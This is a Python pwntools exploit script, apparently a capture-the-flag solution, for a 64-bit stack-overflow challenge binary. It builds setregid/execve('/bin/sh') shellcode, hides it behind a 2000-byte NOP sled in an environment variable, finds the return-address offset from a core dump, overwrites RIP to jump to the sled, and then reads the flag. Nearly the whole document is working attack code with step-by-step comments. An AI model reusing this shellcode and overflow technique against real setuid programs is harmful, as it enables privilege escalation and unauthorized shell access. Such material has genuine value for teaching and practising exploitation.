from pwn import *
import os, re

context.arch = 'amd64'
DEBUG = False
elf = ELF('./stack-ovfl-use-envp-64')

# I first defined the 64-bit shellcode that handles getegid, setregid,
#   and execve using the syscall interface.

shellcode = asm('''
    .att_syntax
    .att_mnemonic
    
    push $108
    pop %rax
    syscall

    mov %rax, %rdi
    mov %rax, %rsi
    push $114
    pop %rax
    syscall

    xor %rdx, %rdx
    push %rdx
    movabs $0x68732f6e69622f2f, %rbx
    push %rbx
    
    mov %rsp, %rdi
    xor %rsi, %rsi
    push $59
    pop %rax
    syscall
''')

# I placed the shellcode into an environmental variable called "SHELLCODE".
#   I used a 2000-byte NOP sled to make the jump more reliable, ensuring
#   that even if the address shifts slightly, the exploit still works.

env = {"SHELLCODE": b'\x90' * 2000 + shellcode}

# I ran the program with my custom environment and sent a cyclic
#   pattern to find the overflow offset.

io = elf.process(env=env)
io.sendline(cyclic(512, n=8))
io.wait()
core = io.corefile

# I searched the core file's stack to find the address of my NOP sled.
#   I also identified the fault address to calculate the exact offset
#   where the 64-bit return address (RIP) is located.

env_address = core.stack.find(b'\x90' * 1000)
fault_address = core.fault_addr
offset = cyclic_find(fault_address, n=8)
os.unlink(core.path)

if DEBUG:
    context.log_level = 'DEBUG'
    context.terminal = ['tmux', 'splitw', '-h']
    io = gdb.debug(elf.path, env=env)
else:
    io = elf.process(env=env)

# I constructed the final payload by padding it to the offset and
#   adding the 64-bit address of the environmental variable. This
#   redirects the program's execution to the NOP sled in the environment.

payload = b'A' * offset
payload += p64(env_address)
io.sendlineafter(b'name: \n', payload)

sleep(0.5)
io.sendline(b"cat flag")
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag)
